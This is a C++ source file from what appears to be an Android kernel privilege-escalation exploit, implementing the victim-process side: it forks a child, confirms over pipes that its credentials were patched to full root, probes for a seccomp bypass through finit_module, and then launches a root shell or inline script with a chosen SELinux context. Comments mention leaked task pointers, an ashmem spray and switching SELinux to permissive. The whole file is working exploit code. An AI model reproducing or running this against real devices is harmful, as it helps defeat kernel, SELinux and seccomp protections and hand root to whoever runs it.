/*
 * LSPrivilege — victim process protocol: spawn, command pipe loop, root handoff.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "session/victim_process.hpp"

#include "attack/ops.hpp"
#include "route/route_api.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"

#include <linux/capability.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/wait.h>

#include <array>
#include <poll.h>

namespace lsprivilege::session::victim {
    /* Bounded verify read: a zombified child (vivo vr.ko tagB) leaves the
     * uid pipe silent forever, and the stock blocking read hangs the run. */
    static int32_t read_verify_timeout(int fd, void *buf, size_t bytes) {
        struct pollfd pfd{};
        pfd.fd = fd;
        pfd.events = POLLIN;
        if (poll(&pfd, 1, 3000) <= 0) return -1;
        return static_cast<int32_t>(read(fd, buf, bytes));
    }
    /* W2 patches the victim's own cred fields in place (no init_cred pointer
 * swap/refcount teardown hazard), so normal handoff no longer keeps the
 * rooted child parked. This helper remains only for the legacy 'P' command;
 * oom_score_adj -1000 keeps lmkd from reclaiming it while parked. */
    static void park_child_process_forever(void) {
        support::UniqueFd adj(open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC));
        if (adj.valid()) {
            const char value[] = "-1000";
            (void) write(adj.get(), value, sizeof(value) - 1);
        }
        for (;;) pause();
    }

    static void child_main(VictimContext &p) {
        p.task_read.reset();
        p.cmd_write.reset();
        p.uid_read.reset();
        setpgid(0, 0); /* own group; the parent kills the whole tree on timeout */
        fcntl(p.uid_write.get(), F_SETFD, FD_CLOEXEC); /* keep the probe pipe out of the
                                          * root shell / ksud chain */
        prctl(PR_SET_NAME, "ghostleaf_0123456789");
        /* The 4.14 backend finds this task through init_task.tasks; the victim
         * only signals readiness through the task pipe. */
        const uintptr_t my_task = 1;
        write(p.task_write.get(), &my_task, sizeof(my_task));
        p.task_write.reset();
        char cmd;
        while (read(p.cmd_read.get(), &cmd, 1) == 1) {
            if (cmd == 'C') {
                W2Probe probe{};
                (void) getresuid(&probe.ruid, &probe.euid, &probe.suid);
                (void) getresgid(&probe.rgid, &probe.egid, &probe.sgid);
                probe.securebits = static_cast<uint32_t>(prctl(PR_GET_SECUREBITS));
                __user_cap_header_struct header{
                        .version = _LINUX_CAPABILITY_VERSION_3, .pid = 0};
                __user_cap_data_struct data[2]{};
                if (syscall(__NR_capget, &header, data) == 0) {
                    probe.cap_effective =
                            static_cast<uint64_t>(data[0].effective) |
                            (static_cast<uint64_t>(data[1].effective) << 32);
                }
                (void) write(p.uid_write.get(), &probe, sizeof(probe));
            } else if (cmd == 'F') {
                /* Forked finit_module probe after W3 cleared TIF_SECCOMP and
             * seccomp.mode: mode==2 re-arms TIF_SECCOMP on fork (probe hits the
             * filter); mode==0 lets it run filter-free to a normal errno. Forked
             * so SIGSYS costs only this. */
                uint32_t code = 0xffffffff;
                int32_t probe_pipe[2];
                if (pipe(probe_pipe) == 0) {
                    pid_t probe = fork();
                    if (probe == 0) {
                        close(probe_pipe[0]);
                        /* Forked probe: keep default SIGSYS so the filter kills it. */
                        signal(SIGSYS, SIG_DFL);
                        errno = 0;
                        long r = syscall(__NR_finit_module, 0, 0, 0);
                        uint32_t out = (r == 0) ? 0 : static_cast<uint32_t>errno;
                        ssize_t nw = write(probe_pipe[1], &out, sizeof(out));
                        (void) nw;
                        _exit(0);
                    }
                    close(probe_pipe[1]);
                    int32_t st = 0;
                    if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                        ssize_t nr = read(probe_pipe[0], &code, sizeof(code));
                        if (nr != static_cast<ssize_t>(sizeof(code))) code = 0xfffffffe;
                    } else {
                        code = 0xfffffffd; /* probe killed by a signal (SIGSYS) */
                    }
                    close(probe_pipe[0]);
                }
                write(p.uid_write.get(), &code, sizeof(code));
            } else if (cmd == 'P') {
                /* w2 rooted this task; park */
                p.cmd_read.reset();
                p.uid_write.reset();
                park_child_process_forever();
            } else if (cmd == 'G' || cmd == 'X') {
                pr_info("handoff: root script inline bytes=%zu\n",
                        config::runtime_config_snapshot().root_script_content.size());
                break;
            }
        }
        p.cmd_read.reset();
        if (getuid() != 0) {
            p.uid_write.reset();
            _exit(1);
        }
        /* Don't leak app-side fds into the root shell chain: ksud/zygisk
     * daemons must not keep their write ends open. */
        /* Every live descriptor above stdio must not leak into the exec chain,
         * however high the soft limit goes; the old 1024 cutoff missed the
         * descriptors the spray opens past it. */
        int32_t fd_limit = 1024;
        struct rlimit nofile_limit{};
        if (getrlimit(RLIMIT_NOFILE, &nofile_limit) == 0 &&
            nofile_limit.rlim_cur != RLIM_INFINITY &&
            nofile_limit.rlim_cur <= static_cast<rlim_t>(1048576)) {
            fd_limit = static_cast<int32_t>(nofile_limit.rlim_cur);
        }
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0) fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
        /* Copy the handoff/script payload onto this process's stack before the
         * worker fork/exec.  It is passed to sh via -c, so no script file or
         * /proc/self/fd path is needed.  A stack copy also survives the fork
         * without relying on post-fork heap storage. */
        const bool script_mode = config::runtime_config_snapshot().script_mode;
        const std::string &root_script =
                config::runtime_config_snapshot().root_script_content;
        if (root_script.empty() && !script_mode) {
            pr_warning("handoff: inline root script missing/size=%zu\n",
                       root_script.size());
            _exit(1);
        }
        constexpr size_t kMaxInlineScript = 131071;
        if (root_script.size() > kMaxInlineScript) {
            pr_warning("handoff: inline root script too large size=%zu\n",
                       root_script.size());
            _exit(1);
        }
        char *script_arg = static_cast<char *>(
                __builtin_alloca(root_script.size() + 1));
        memcpy(script_arg, root_script.data(), root_script.size());
        script_arg[root_script.size()] = '\0';
        const bool interactive = !script_mode;
        pid_t worker = fork();
        if (worker == 0) {
            if (interactive && isatty(STDIN_FILENO)) {
                /* Stay in the invoking terminal's session, but move the worker
                 * into its own foreground process group so /system/bin/sh -i
                 * gets a controlling tty and full job control. */
                (void) setpgid(0, 0);
                struct sigaction ignore{}, old_ttou{};
                memset(&ignore, 0, sizeof(ignore));
                ignore.sa_handler = SIG_IGN;
                sigemptyset(&ignore.sa_mask);
                (void) sigaction(SIGTTOU, &ignore, &old_ttou);
                (void) tcsetpgrp(STDIN_FILENO, getpgrp());
                (void) sigaction(SIGTTOU, &old_ttou, nullptr);
            } else {
                /* Detached session for non-interactive handoff. */
                if (setsid() < 0) _exit(1);
            }
            if (script_mode) {
                const std::string &context =
                        config::runtime_config_snapshot().shell_context;
                if (!context.empty()) {
                    support::UniqueFd attr(
                            open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC));
                    if (!attr.valid()) {
                        pr_warning("handoff: open context attr failed errno=%d\n", errno);
                    } else if (write(attr.get(), context.data(), context.size()) !=
                               static_cast<ssize_t>(context.size())) {
                        pr_warning("handoff: set context failed errno=%d\n", errno);
                    }
                }
            }
            execl("/system/bin/sh", "sh", "-c", script_arg,
                  static_cast<char *>(nullptr));
            pr_warning("execl inline root script failed errno=%d\n", errno);
            _exit(1);
        }
        pr_info("handoff: root shell worker pid=%d\n", worker);
        if (worker < 0) {
            pr_warning("fork() for root shell failed errno=%d; exiting rooted child\n", errno);
            p.uid_write.reset();
            _exit(1);
        }
        /* Release inherited exploit fds (the ashmem candidates point at the
         * holder thread's stack-resident fops table) before exiting. The
         * worker's copies are CLOEXEC and close on exec. */
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            if (fcntl(fd, F_GETFD) >= 0) close(fd);
        }
        /* Drop the victim's copies of stdio too: the worker keeps its own
         * references so the invoking terminal/pipe sees EOF once the root
         * shell/script exits. Wait for the worker in both modes so the parent
         * tracks the real shell or script lifetime with waitpid(). */
        close(STDIN_FILENO);
        close(STDOUT_FILENO);
        close(STDERR_FILENO);
        p.uid_write.reset();
        int32_t worker_status = 0;
        while (waitpid(worker, &worker_status, 0) < 0 && errno == EINTR) {
        }
        _exit(0);
    }

    static pid_t spawn_child(VictimContext &p) {
        std::array<int32_t, 2> p1{}, p2{}, p3{};
        if (pipe(p1.data()) < 0 || pipe(p2.data()) < 0 || pipe(p3.data()) < 0) return -1;
        p.task_read.reset(p1[0]);
        p.task_write.reset(p1[1]);
        p.cmd_read.reset(p2[0]);
        p.cmd_write.reset(p2[1]);
        p.uid_read.reset(p3[0]);
        p.uid_write.reset(p3[1]);
        pid_t child = fork();
        if (child < 0) return -1;
        if (child == 0) {
            child_main(p);
            _exit(1);
        }
        p.task_write.reset();
        p.cmd_read.reset();
        p.uid_write.reset();
        p.set_child(child);
        return child;
    }

    /* Fork the victim and read back the task pointer perf leaked. */
    std::optional<VictimSpawn> spawn_victim(VictimContext &p) {
        pid_t child = spawn_child(p);
        if (child < 0) return std::nullopt;
        uintptr_t task = 0;
        ssize_t nr = read(p.task_read.get(), &task, sizeof(task));
        p.task_read.reset();
        const uintptr_t leaked = (nr == static_cast<ssize_t>(sizeof(task)))
                                     ? task
                                     : 0;
        return VictimSpawn{child, leaked};
    }

    int32_t verify_selinux_stage(void *context) {
        (void) context;
        if (!attack::check_selinux_off()) return 0;
        pr_success("SELinux permissive\n");
        return 1;
    }

    int32_t verify_w2_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "C", 1) != 1) return 0;

        W2Probe probe{};
        if (read_verify_timeout(stage->pipes.uid_read.get(), &probe,
                                sizeof(probe)) !=
            static_cast<ssize_t>(sizeof(probe))) {
            pr_warning("child credential read timed out (3s); child silent\n");
            return 0;
        }
        pr_info("child ids=%u/%u/%u %u/%u/%u securebits=%u caps=%016llx\n",
                probe.ruid, probe.euid, probe.suid, probe.rgid, probe.egid,
                probe.sgid, probe.securebits,
                static_cast<unsigned long long>(probe.cap_effective));
        if (probe.ruid != 0 || probe.euid != 0 || probe.suid != 0 ||
            probe.rgid != 0 || probe.egid != 0 || probe.sgid != 0 ||
            probe.securebits != 0 || probe.cap_effective != ~0ULL) {
            return 0;
        }
        pr_success("child is root with full credentials!\n");
        return 1;
    }

    int32_t verify_seccomp_probe_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "F", 1) != 1) return 0;

        uint32_t code = 0;
        if (read_verify_timeout(stage->pipes.uid_read.get(), &code, sizeof(code)) !=
            static_cast<ssize_t>(sizeof(code))) {
            pr_warning("seccomp probe read timed out (3s)\n");
            return 0;
        }
        pr_info("seccomp finit_module probe = 0x%x\n", code);
        /* SIGSYS (0xfffffffd) = filter kills; EPERM/ENOSYS = its RET_ERRNO actions.
     * With root credential fields + permissive SELinux a real probe fails
     * with a normal errno instead. */
        if (code == 0xfffffffd || code == 0xfffffffe || code == 0xffffffff ||
            code == 1 || code == 38) {
            return 0;
        }
        pr_success("child seccomp filter bypassed (finit_module errno=%u)\n", code);
        return 1;
    }

} // namespace lsprivilege::session::victim
